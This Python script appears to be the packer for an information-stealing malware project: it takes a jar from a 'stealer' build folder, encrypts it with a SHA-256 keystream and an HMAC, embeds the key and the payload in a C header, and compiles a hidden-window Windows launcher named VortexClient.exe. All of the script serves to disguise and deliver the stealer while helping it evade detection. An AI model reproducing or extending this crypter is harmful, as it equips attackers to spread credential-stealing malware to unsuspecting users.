#!/usr/bin/env python3
"""Encrypts VortexClient.jar with SHA256-CTR and compiles the native launcher stub."""
from __future__ import annotations

import hashlib
import hmac
import os
import secrets
import shutil
import struct
import subprocess
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent
JAR = ROOT.parent / "stealer" / "build" / "VortexClient.jar"
MAGIC = b"VXRC"
HEADER_LEN = 4 + 32 + 16  # magic + salt/HMAC key + 16-byte HMAC


def keystream(key: bytes, length: int) -> bytes:
    out = bytearray()
    counter = 0
    while len(out) < length:
        out.extend(hashlib.sha256(key + struct.pack("<I", counter)).digest())
        counter += 1
    return bytes(out[:length])


def main() -> int:
    if not JAR.is_file():
        print(f"[!] missing {JAR} — build the jar first (stealer/build.bat)")
        return 1

    key = secrets.token_bytes(32)
    raw = JAR.read_bytes()

    # Stub derives enc| and mac| keys from this single 32-byte master key.
    enc_key = hashlib.sha256(b"enc|" + key).digest()
    mac_key = hashlib.sha256(b"mac|" + key).digest()
    ks = keystream(enc_key, len(raw))
    body = bytes(a ^ b for a, b in zip(raw, ks))
    mac = hmac.new(mac_key, MAGIC + body, hashlib.sha256).digest()[:16]
    payload = MAGIC + body + mac

    header = "".join(f"0x{b:02x}," for b in key)
    lines = [f"static const unsigned char g_key[32] = {{{header}}};"]
    lines.append(f"static const unsigned int g_len = {len(payload)}u;")
    lines.append("static const unsigned char g_payload[] = {")
    for i in range(0, len(payload), 16):
        lines.append("    " + "".join(f"0x{b:02x}," for b in payload[i:i + 16]))
    lines.append("};")
    (ROOT / "payload.h").write_text("\n".join(lines) + "\n", encoding="ascii")

    generated = (ROOT / "stub_generated.cpp").read_text(encoding="utf-8")
    compiler = shutil.which("cl") or shutil.which("g++")
    out_exe = ROOT / "VortexClient.exe"
    if compiler and Path(compiler).name.lower() == "cl.exe":
        cmd = ["cl", "/nologo", "/O2", "/W4", "/EHsc", "/std:c++17",
               "/DUNICODE", "/D_UNICODE", "/Fe:" + str(out_exe),
               str(ROOT / "stub_generated.cpp"), "advapi32.lib", "shell32.lib"]
        subprocess.run(cmd, check=True, cwd=ROOT)
        for suffix in (".obj",):
            p = ROOT / ("stub_generated" + suffix)
            if p.exists():
                p.unlink()
        print(f"[+] {out_exe} ({out_exe.stat().st_size} bytes)")
    elif compiler:
        cmd = ["g++", "-O2", "-s", "-std=c++17", "-mwindows",
               "-o", str(out_exe), str(ROOT / "stub_generated.cpp"), "-ladvapi32", "-lshell32"]
        subprocess.run(cmd, check=True, cwd=ROOT)
        print(f"[+] {out_exe} ({out_exe.stat().st_size} bytes)")
    else:
        print("[!] no cl.exe or g++ on PATH — compile stub_generated.cpp on a Windows host:")
        print("    cl /nologo /O2 /W4 /EHsc /std:c++17 /DUNICODE /D_UNICODE stub_generated.cpp advapi32.lib shell32.lib")
        print("    or: g++ -O2 -s -std=c++17 -mwindows stub_generated.cpp -ladvapi32 -lshell32 -o VortexClient.exe")
    return 0


if __name__ == "__main__":
    sys.exit(main())
